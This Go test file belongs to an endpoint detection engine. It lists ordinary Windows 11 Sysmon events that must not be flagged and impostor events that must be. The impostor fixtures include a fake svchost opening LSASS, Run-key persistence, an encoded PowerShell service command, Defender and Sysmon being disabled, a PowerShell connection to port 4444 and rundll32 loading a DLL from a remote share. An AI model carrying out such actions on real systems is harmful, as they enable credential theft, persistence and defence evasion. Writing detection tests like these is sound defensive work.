// ─────────────────────────────────────────────────────────────────────────────
//  Palamedes (codename OSIA) · Intent-Behaviour Divergence for the endpoint
//
//  File:         internal/engine/quiet_vm_test.go
//  Description:  Ordinary Windows 11 background activity, as the shipped
//                Sysmon configuration records it, on a machine Palamedes has
//                only just met (empty baseline, and most processes started
//                before it, so their parents are unknown). None of it may
//                reach medium: that is what tests T3 and L8 of
//                docs/TESTING.md expect of a fresh VM. Its mirror image is
//                here too: the same actions by an impostor (the same name in
//                a folder anyone can write to, the same program told to run
//                something else) must still be reported.
//  Author:       Rayyan Umair
//  Copyright:    © 2026 Rayyan Umair. All rights reserved.
// ─────────────────────────────────────────────────────────────────────────────

package engine

import (
	"testing"
	"time"

	"palamedes/internal/event"
	"palamedes/internal/security"
)

// quiet lists what a fresh Windows 11 VM does by itself or in everyday use.
var quiet = []struct {
	name string
	e    event.Event
}{
	{"Defender updates its own state", event.Event{Kind: event.Registry, Key: "mp", Image: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26\MsMpEng.exe`, Path: `HKLM\SOFTWARE\Microsoft\Windows Defender\Signature Updates\SignaturesLastUpdated`, Value: "Binary Data"}},
	{"Defender reads LSASS", event.Event{Kind: event.ProcessOpen, Key: "mp", Image: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26\MsMpEng.exe`, TargetImage: sys32 + "lsass.exe", Access: "0x1010"}},
	{"svchost reads LSASS", event.Event{Kind: event.ProcessOpen, Key: "svc1", Image: sys32 + "svchost.exe", TargetImage: sys32 + "lsass.exe", Access: "0x1000"}},
	{"VMware Tools reads LSASS", event.Event{Kind: event.ProcessOpen, Key: "vmt", Image: `C:\Program Files\VMware\VMware Tools\vmtoolsd.exe`, TargetImage: sys32 + "lsass.exe", Access: "0x1410"}},
	{"Task Manager lists processes", event.Event{Kind: event.ProcessOpen, Key: "tm", ParentKey: "explorer", Image: sys32 + "Taskmgr.exe", TargetImage: sys32 + "lsass.exe", Access: "0x1400"}},
	{"background activity moderator", event.Event{Kind: event.Registry, Key: "svc2", Image: sys32 + "svchost.exe", Path: `HKLM\System\CurrentControlSet\Services\bam\State\UserSettings\S-1-5-21-1\\Device\HarddiskVolume3\Windows\explorer.exe`, Value: "Binary Data"}},
	{"network settings", event.Event{Kind: event.Registry, Key: "svc3", Image: sys32 + "svchost.exe", Path: `HKLM\System\CurrentControlSet\Services\Tcpip\Parameters\Interfaces\{1}\LeaseObtainedTime`, Value: "DWORD (0x1)"}},
	{"time service", event.Event{Kind: event.Registry, Key: "svc4", Image: sys32 + "svchost.exe", Path: `HKLM\System\CurrentControlSet\Services\W32Time\Config\LastKnownGoodTime`, Value: "QWORD"}},
	{"services.exe service start type", event.Event{Kind: event.Registry, Key: "scm", Image: sys32 + "services.exe", Path: `HKLM\System\CurrentControlSet\Services\BITS\Start`, Value: "DWORD (0x00000003)"}},
	{"kernel driver state", event.Event{Kind: event.Registry, Key: "sys", Image: "System", Path: `HKLM\System\CurrentControlSet\Services\vmci\Parameters\x`, Value: "DWORD (0x1)"}},
	{"Explorer startup notification", event.Event{Kind: event.Registry, Key: "explorer", Image: `C:\Windows\explorer.exe`, Path: `HKU\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\RunNotification\StartupTNotiOneDrive`, Value: "DWORD (0x1)"}},
	{"Explorer opens the Run key", event.Event{Kind: event.Registry, Key: "explorer", Image: `C:\Windows\explorer.exe`, Path: `HKU\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run`}},
	{"Edge registers its auto-launch", event.Event{Kind: event.Registry, Key: "edge", ParentKey: "explorer", Image: `C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`, Path: `HKU\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run\MicrosoftEdgeAutoLaunch_AB12`, Value: `"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --no-startup-window --win-session-start`}},
	{"OneDrive registers itself", event.Event{Kind: event.Registry, Key: "od", Image: `C:\Users\tester\AppData\Local\Microsoft\OneDrive\OneDrive.exe`, Path: `HKU\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run\OneDrive`, Value: `"C:\Users\tester\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background`}},
	{"recent-file shortcut", event.Event{Kind: event.FileCreate, Key: "explorer", Image: `C:\Windows\explorer.exe`, Path: `C:\Users\tester\AppData\Roaming\Microsoft\Windows\Recent\notes.lnk`}},
	{"Edge downloads an installer", event.Event{Kind: event.FileCreate, Key: "edge", Image: `C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`, Path: `C:\Users\tester\Downloads\7z-x64.exe`}},
	{"OneDrive updates itself", event.Event{Kind: event.FileCreate, Key: "od", Image: `C:\Users\tester\AppData\Local\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe`, Path: `C:\Users\tester\AppData\Local\Temp\OneDriveSetup.exe`}},
	{"DISM unpacks to Temp", event.Event{Kind: event.FileCreate, Key: "cm", Image: sys32 + "cleanmgr.exe", Path: `C:\Users\tester\AppData\Local\Temp\1A2B\DismHost.exe`}},
	{"PowerShell policy probe", event.Event{Kind: event.FileCreate, Key: "psx", ParentKey: "explorer", Image: sys32 + `WindowsPowerShell\v1.0\powershell.exe`, Path: `C:\Users\tester\AppData\Local\Temp\__PSScriptPolicyTest_abc.xyz.ps1`}},
	{"svchost talks to Microsoft", event.Event{Kind: event.Network, Key: "svc5", Image: sys32 + "svchost.exe", DestIP: "20.190.1.1", DestPort: 443, Protocol: "tcp"}},
	{"Edge browses", event.Event{Kind: event.Network, Key: "edge", Image: `C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`, DestIP: "203.0.113.4", DestPort: 443, Protocol: "tcp"}},
	{"network discovery broadcast", event.Event{Kind: event.Network, Key: "sys", Image: "System", DestIP: "192.168.1.255", DestPort: 137, Protocol: "udp"}},
	{"scheduled maintenance rundll32", event.Event{Kind: event.ProcessStart, Key: "rd1", ParentKey: "svc6", Image: sys32 + "rundll32.exe", ParentImage: sys32 + "svchost.exe", CommandLine: `C:\Windows\system32\rundll32.exe Startupscan.dll,SusRunTask`}},
	{"telemetry task", event.Event{Kind: event.ProcessStart, Key: "ct", ParentKey: "svc6", Image: sys32 + "CompatTelRunner.exe", ParentImage: sys32 + "svchost.exe", CommandLine: "CompatTelRunner.exe"}},
	{"console host", event.Event{Kind: event.ProcessStart, Key: "ch", ParentKey: "svc6", Image: sys32 + "conhost.exe", ParentImage: sys32 + "svchost.exe", CommandLine: "conhost.exe 0xffffffff -ForceV1"}},
	{"a link opened by an app", event.Event{Kind: event.ProcessStart, Key: "rd2", ParentKey: "explorer", Image: sys32 + "rundll32.exe", ParentImage: `C:\Windows\explorer.exe`, CommandLine: `rundll32.exe url.dll,FileProtocolHandler https://example.com/`}},
	{"the user opens a terminal", event.Event{Kind: event.ProcessStart, Key: "wt", ParentKey: "explorer", Image: sys32 + `WindowsPowerShell\v1.0\powershell.exe`, ParentImage: `C:\Windows\explorer.exe`, CommandLine: `"powershell.exe"`}},
	{"VMware Tools scripts", event.Event{Kind: event.ProcessStart, Key: "vmc", ParentKey: "vmt", Image: sys32 + "cmd.exe", ParentImage: `C:\Program Files\VMware\VMware Tools\vmtoolsd.exe`, CommandLine: `C:\Windows\system32\cmd.exe /c ""C:\Program Files\VMware\VMware Tools\poweron-vm-default.bat""`}},
	{"Edge updater", event.Event{Kind: event.ProcessStart, Key: "eu", ParentKey: "svc6", Image: `C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe`, ParentImage: sys32 + "svchost.exe", CommandLine: "MicrosoftEdgeUpdate.exe /c"}},
	{"Edge installer", event.Event{Kind: event.ProcessStart, Key: "es", ParentKey: "eu", Image: `C:\Program Files (x86)\Microsoft\EdgeUpdate\Install\{1}\EDGEMITMP_1.tmp\setup.exe`, ParentImage: `C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe`, CommandLine: "setup.exe --install-archive"}},
}

// loud lists the same kinds of action done by something else.
var loud = []struct {
	name string
	e    event.Event
}{
	{"fake svchost reads LSASS", event.Event{Kind: event.ProcessOpen, Key: "x", Image: `C:\Users\tester\AppData\Local\Temp\svchost.exe`, TargetImage: sys32 + "lsass.exe", Access: "0x1010"}},
	{"Task Manager's name outside Windows", event.Event{Kind: event.ProcessOpen, Key: "x", Image: `C:\Users\Public\Taskmgr.exe`, TargetImage: sys32 + "lsass.exe", Access: "0x1FFFFF"}},
	{"a program in Temp adds itself to Run", event.Event{Kind: event.Registry, Key: "x", Image: `C:\Users\tester\AppData\Local\Temp\a.exe`, Path: `HKU\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run\a`, Value: `C:\Users\tester\AppData\Local\Temp\a.exe`}},
	{"fake OneDrive adds itself to Run", event.Event{Kind: event.Registry, Key: "x", Image: `C:\Users\tester\AppData\Roaming\OneDrive.exe`, Path: `HKU\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run\OneDrive`, Value: `C:\Users\tester\AppData\Roaming\OneDrive.exe`}},
	{"Edge registers something else", event.Event{Kind: event.Registry, Key: "x", Image: `C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe`, Path: `HKU\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run\a`, Value: `C:\Users\tester\Downloads\a.exe`}},
	{"a service that runs from a user folder", event.Event{Kind: event.Registry, Key: "x", Image: sys32 + "services.exe", Path: `HKLM\System\CurrentControlSet\Services\upd\ImagePath`, Value: `C:\Users\Public\upd.exe`}},
	{"a service that runs a command shell", event.Event{Kind: event.Registry, Key: "x", Image: sys32 + "services.exe", Path: `HKLM\System\CurrentControlSet\Services\upd\ImagePath`, Value: `%COMSPEC% /c powershell -enc AAAA`}},
	{"Defender switched off by policy", event.Event{Kind: event.Registry, Key: "x", Image: sys32 + "reg.exe", Path: `HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\DisableAntiSpyware`, Value: "DWORD (0x00000001)"}},
	{"a Defender exclusion", event.Event{Kind: event.Registry, Key: "x", Image: `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26\MsMpEng.exe`, Path: `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Users`, Value: "DWORD (0x00000000)"}},
	{"the Sysmon service disabled", event.Event{Kind: event.Registry, Key: "x", Image: sys32 + "services.exe", Path: `HKLM\System\CurrentControlSet\Services\Sysmon\Start`, Value: "DWORD (0x00000004)"}},
	{"a shortcut in Startup", event.Event{Kind: event.FileCreate, Key: "x", Image: `C:\Windows\explorer.exe`, Path: `C:\Users\tester\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.lnk`}},
	{"PowerShell drops a program", event.Event{Kind: event.FileCreate, Key: "x", Image: sys32 + `WindowsPowerShell\v1.0\powershell.exe`, Path: `C:\Users\tester\AppData\Local\Temp\a.exe`}},
	{"PowerShell connects out", event.Event{Kind: event.Network, Key: "x", Image: sys32 + `WindowsPowerShell\v1.0\powershell.exe`, DestIP: "203.0.113.4", DestPort: 4444, Protocol: "tcp"}},
	{"rundll32 runs a remote script", event.Event{Kind: event.ProcessStart, Key: "x", ParentKey: "explorer", Image: sys32 + "rundll32.exe", ParentImage: `C:\Windows\explorer.exe`, CommandLine: `rundll32.exe url.dll,FileProtocolHandler https://a.example/ & \\a.example\s\x.dll,Run`}},
	{"a shortcut that starts a hidden shell", event.Event{Kind: event.ProcessStart, Key: "x", ParentKey: "explorer", Image: sys32 + "cmd.exe", ParentImage: `C:\Windows\explorer.exe`, CommandLine: `"cmd.exe" /c start /min a.bat`}},
	{"a downloaded script", event.Event{Kind: event.ProcessStart, Key: "x", ParentKey: "explorer", Image: sys32 + "wscript.exe", ParentImage: `C:\Windows\explorer.exe`, CommandLine: `"wscript.exe" "C:\Users\tester\Downloads\invoice.js"`}},
	{"a program in Downloads starts a shell", event.Event{Kind: event.ProcessStart, Key: "x", ParentKey: "z", Image: sys32 + "cmd.exe", ParentImage: `C:\Users\tester\Downloads\setup.exe`, CommandLine: `cmd.exe`}},
}

// strongest plays e on a fresh VM and returns the strongest finding it is in.
func strongest(t *testing.T, e event.Event, away bool) (best security.Finding) {
	t.Helper()
	v := newLiveVM(t)
	v.notepad()
	if away {
		v.now = v.now.Add(15 * time.Minute)
	}
	v.in(e)
	for _, f := range v.e.Security.Findings(false) {
		for _, ev := range f.Events {
			if ev.Key == e.Key && f.Score > best.Score {
				best = f
			}
		}
	}
	return best
}

func TestFreshWindowsIsQuiet(t *testing.T) {
	for _, away := range []bool{false, true} {
		for _, q := range quiet {
			if f := strongest(t, q.e, away); security.Rank(f.Severity) >= security.Rank(security.Medium) {
				t.Errorf("away=%v  %-38s %-8s %.2f %s", away, q.name, f.Severity, f.Score, f.Title)
			}
		}
	}
}

func TestImpostorsAreNotQuiet(t *testing.T) {
	for _, away := range []bool{false, true} {
		for _, q := range loud {
			if f := strongest(t, q.e, away); security.Rank(f.Severity) < security.Rank(security.Medium) {
				t.Errorf("away=%v  %-38s %-8s %.2f %s", away, q.name, f.Severity, f.Score, f.Title)
			}
		}
	}
}
